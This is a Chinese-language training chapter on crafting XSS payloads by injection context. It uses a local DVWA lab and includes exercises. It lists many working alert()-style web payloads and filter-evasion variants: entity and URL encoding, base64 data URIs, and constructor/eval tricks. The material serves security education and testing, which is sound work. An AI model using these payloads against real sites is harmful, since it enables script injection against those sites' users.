XSS Payload
========================================

本节导学
----------------------------------------
本节讲 payload 怎么造。核心只有一句话：payload 的形状由它落地的上下文决定，而不是由你想执行什么决定。同一段 ``alert(1)``，放在 HTML 文本里要标签，放在属性里要引号，放在 JS 字符串里要先逃出字符串。学完你应当能看一段响应源码就判断出该用哪种闭合方式，并在长度或字符受限时做出等价变形。

原理
----------------------------------------
浏览器的 HTML 解析器是一个状态机：它按字符流一点点判断"我现在是在标签之间、在属性名里、在属性值里、还是在脚本里"。payload 能执行的前提，是它正好推动状态机进入"脚本/事件处理器"状态。类比开锁：锁孔的形状（上下文）决定了你该用哪把钥匙，拿错钥匙不是"力气不够"，而是根本没对准。

因果链：响应片段决定上下文 → 上下文决定需要先闭合什么 → 闭合后写入能触发的标签或事件 → 事件里的 JS 在目标源执行。所以构造顺序永远是"看上下文 → 找闭合 → 换触发方式 → 再看过滤"。

分类与判断
----------------------------------------
按落地区分五类，判据取自响应源码里 payload 两侧的字符：

- HTML 文本内：payload 两侧是 ``<div>`` 之类的标签。判据是输入后源码里出现裸的 ``<``。
- 属性值内：payload 落在 ``value="..."`` 或 ``href=...`` 里。判据是能看到自己输入的内容被引号包着。
- JS 字符串内：payload 落在 ``var a = '...'`` 里。判据是输入的引号被转义成 ``\'`` 或直接被吞。
- URL 属性内：落点是 ``href``、``src``、``action``。判据是能否控制协议前缀。
- CSS 内：落点是 ``style`` 属性或 ``<style>`` 块。判据是能否闭合声明。

再按限制分两类：长度受限（字段有 maxlength 或后端截断）与字符受限（过滤关键字或符号）。两者的解法完全不同，前者靠压缩，后者靠变形。

前置知识速查
----------------------------------------
HTML 实体。用十进制或十六进制表示字符，浏览器解析后还原：

::

    &lt;   &#60;   &#x3c;      都是 <
    &#x6a;avascript:alert(1)   解析后是 javascript:alert(1)

JS 转义。用于已进入脚本字符串的场景：

::

    \u0061lert(1)     等价于 alert(1)
    \x61lert(1)       同上

协议与伪协议。URL 属性里最有效的一类：

::

    javascript:alert(1)
    data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==

环境准备
----------------------------------------
准备一个能改响应上下文的本地页面，练"同一 payload 换上下文"的对照：

::

    docker run -d --name dvwa -p PORT:80 vulnerables/web-dvwa
    # 反射、存储、DOM 三个模块都可用于验证

再备一个在线实验环境做过滤对抗，判据以实验是否完成为准。带外收信用占位 OAST_DOMAIN。

分步实操
----------------------------------------
Step 1：HTML 文本内
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
做什么：直接写标签。优先选不需要用户交互的触发方式。

::

    <script>alert(document.domain)</script>
    <img src=x onerror=alert(document.domain)>
    <svg onload=alert(document.domain)>
    <details open ontoggle=alert(document.domain)>
    <body onload=alert(document.domain)>

适用条件：输入落在标签之间，且 ``<`` 没有被实体编码。验证方法：响应里 payload 原样出现，浏览器弹窗显示域名。

坑：``<script>`` 常被优先过滤，``img`` 与 ``svg`` 存活率更高；``alert`` 被禁用时换 ``console.log``。

Step 2：属性值内
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
做什么：先闭合当前引号，再挂一个事件处理器。

::

    " onmouseover="alert(1)
    ' onmouseover='alert(1)
    " autofocus onfocus="alert(1)
    "><img src=x onerror=alert(1)>

适用条件：能确认包住 payload 的引号类型（看源码），且引号没有被编码。验证方法：鼠标移上去或页面加载时弹窗。

坑：``onmouseover`` 需要交互，自动化验证时改用 ``onfocus`` 加 ``autofocus``，无需鼠标。

Step 3：JS 字符串内
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
做什么：先闭合字符串与语句，再执行；用注释吃掉后面的残留代码。

::

    ';alert(1)//
    ";alert(1)//
    '-alert(1)-'
    \';alert(1)//

适用条件：payload 落在 ``<script>`` 内的引号字符串里。验证方法：控制台无语法错误且弹窗出现。

坑：若反斜杠被转义，``\'`` 会变成字面量，此时改用 ``</script>`` 提前结束脚本块，再写新标签。

Step 4：URL 属性与 CSS 内
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
做什么：URL 属性换伪协议，CSS 里闭合声明后引入外部资源。

::

    <a href="javascript:alert(1)">M</a>
    <iframe src="javascript:alert(1)"></iframe>
    <form><button formaction="javascript:alert(1)">M</button></form>
    <base href="javascript:alert(1)//">
    <div style="background:url(javascript:alert(1))">

适用条件：能控制属性值且协议前缀未被强制补全。验证方法：点击元素时执行；样式注入则观察是否发起外部请求。

坑：现代浏览器对 ``javascript:`` 在部分属性中有限制，``srcdoc`` 与 ``data:`` 更稳：

::

    <iframe srcdoc="<script>alert(1)</script>"></iframe>
    <object data="data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==">

Step 5：编码变形
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
做什么：按被过滤的字符选变形方式，一次只改一处。

::

    # 大小写绕过（针对区分大小写的黑名单）
    <sCrIpT>alert(1)</sCrIpT>

    # HTML 实体绕过（针对按字面匹配 <script> 的规则）
    <a href="&#x6a;avascript:alert(1)">M</a>

    # URL 编码绕过（针对只检查原始查询串的规则）
    %3cscript%3ealert(1)%3c/script%3e

    # JS 转义绕过（已进入脚本字符串时）
    \u0061lert(1)

    # base64 绕过（data 协议内）
    data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==

适用条件与验证：每种变形都要求"前后对比只改这一处"，验证以弹窗或带外请求为准。变形后不生效，先回看响应里 payload 被改成了什么。

Step 6：长度限制与字符受限
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
做什么：字段很短或过滤了字母数字时，用压缩写法与构造调用。

::

    # 拆分与拼接，绕过关键字匹配
    <script>top["al"+"ert"](1)</script>
    <script>top[/al/.source+/ert/.source](1)</script>

    # 不用字母的调用：借构造函数
    <script>[].constructor.constructor("alert(1)")()</script>
    <script>(()=>{})["constructor"]("alert(1)")()</script>

    # 分片写入，最后统一执行
    <script>s="al";s+="ert(1)";eval(s)</script>

适用条件：确认了最大长度（逐字符截断测试）或确认了字符黑名单。验证方法：把 payload 长度与限制对齐，看是否被截断成半截标签。

坑：``[].constructor.constructor`` 在严格 CSP 下会被拦；无字母场景优先考虑借页面已有的函数名，而不是硬造。

验证与判读
----------------------------------------
成功的判据：payload 在响应中保持可利用形态（未被编码成文本）、浏览器确实执行（弹窗/带外/控制台输出）、执行源为目标域。三条缺一，就只能算"半通"。

失败时先查三件事：上下文判错（把属性当文本处理）；闭合符被吞（引号被转义）；过滤发生在客户端（改包后即可通过）。

常见坑
----------------------------------------
- 一套 payload 打所有位置：上下文一变就全废，必须先看源码。
- 只测 ``<script>``：现代过滤对它的拦截率最高，事件标签存活率更好。
- 在 ``<textarea>``、``<title>`` 里硬塞标签：这些是 RCDATA，必须先闭合容器。

练习
----------------------------------------
1. 为"HTML 文本内"与"属性值内"各写三条 payload，并说明适用条件。
2. 在 40 字符限制下写出可执行的 payload。
3. 目标过滤了 ``alert`` 与 ``(``，构造一条仍可证明执行的 payload。
4. 综合题：目标把 ``<`` ``>`` 编码、过滤 ``on`` 开头的属性名，但允许 ``<a href>``，设计一条可用 payload。

小结
----------------------------------------
payload 的形状由上下文决定：先看落点，再找闭合，之后才谈变形；验证永远以"执行证据"为准。

参考链接
----------------------------------------
- `OWASP: XSS Filter Evasion Cheat Sheet <https://cheatsheetseries.owasp.org/cheatsheets/XSS_Filter_Evasion_Cheat_Sheet.html>`_
- `PortSwigger: XSS cheat sheet <https://portswigger.net/web-security/cross-site-scripting/cheat-sheet>`_
- `PayloadsAllTheThings: XSS <https://github.com/swisskyrepo/PayloadsAllTheThings>`_
